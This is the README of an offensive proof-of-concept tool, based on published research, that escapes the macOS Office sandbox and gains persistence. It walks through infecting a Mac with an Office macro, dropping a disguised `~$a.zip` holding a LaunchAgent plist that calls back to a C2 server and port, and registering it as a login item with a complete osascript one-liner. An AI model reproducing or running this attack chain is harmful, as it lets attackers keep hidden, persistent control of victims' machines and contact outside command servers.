# JXA-Persistency

MacOS office sandbox escape + persistency, written using JXA and the Objective-C bridge. Based on Patrick Wardle's research [here](https://objective-see.com/blog/blog_0x4B.html), I didn't find any PoC so I wrote one in JXA (Javascript for Automation), that can also integrate with Objective-C.

JXA is built in to MacOS, after unprivileged remote command execution on a machine, we can add a login item pointing to a plist that will later be executed by the OS.

Following is an example flow, from an office macro execution standpoint (although this can be abused to other vectors as well)

- Infect a MacoS endpoint with an office Macro (So we're running with VB execution context)
- Upload a zip archive named `~$a.zip` to the `/Users/youruser/Library` folder
  - The zip should contain a folder named `LaunchAgents`, containing a plist file, which will be what you're trying to run with OS context later
  - The reason for the `~$` at the beginning of the filename is to bypass MacOS Office sandbox rules, that prevent writing of files with the exception of files beginning with `~$` which Office uses for temp files it writes
- Run the jxa.js payload\* which will register a login item, pointing to the recently placed `~$a.zip`
- At next login, MacOS by design will unzip `.zip` files located at the `Library` folders, meaning the inner folder and its content will be placed as `/Users/youruser/Library/LaunchAgents/your.plist`. nothing will run yet at this point.
- At the next login (yes, a second time) the operating system will find the plist previously opened at `/Users/youruser/Library/LaunchAgents/your.plist`, and run it
- `.plist` files can invoke shell commands, and if not detected until this point - may allow you to run arbitrary bash in the context of the operating system.

# Usage

1. Edit `LaunchAgents/com.example.myapp.plist` and replace `YOUR_C2_SERVER` and `YOUR_PORT` with your listener's address and port. Then compile it to binary format:

```bash
plutil -convert binary1 LaunchAgents/com.example.myapp.plist
```

To convert back to readable XML at any time:

```bash
plutil -convert xml1 LaunchAgents/com.example.myapp.plist
```

2. Place the zip containing the plist at target OS
2. Place the zip containing the plist at target OS
3. Execute the JXA, following is an example running the jxa.js as a oneliner to fit `osascript`:

```
osascript -l JavaScript -e 'ObjC.import("CoreFoundation");ObjC.import("CoreServices");var u=ObjC.unwrap($.NSUserName());var c=$.CFStringCreateWithCString(0,"/Users/"+u+"/Library/~$a.zip",0);var r=$.CFStringCreateWithFormat($.kCFAllocatorDefault,null,c);var a=$.CFURLCreateWithFileSystemPath($.kCFAllocatorDefault,r,$.kCFURLPOSIXPathStyle,1);var l=$.LSSharedFileListCreate($.kCFAllocatorDefault,$.kLSSharedFileListSessionLoginItems,null);$.LSSharedFileListInsertItemURL(l,$.kLSSharedFileListItemLast,null,null,a,null,null);'
```
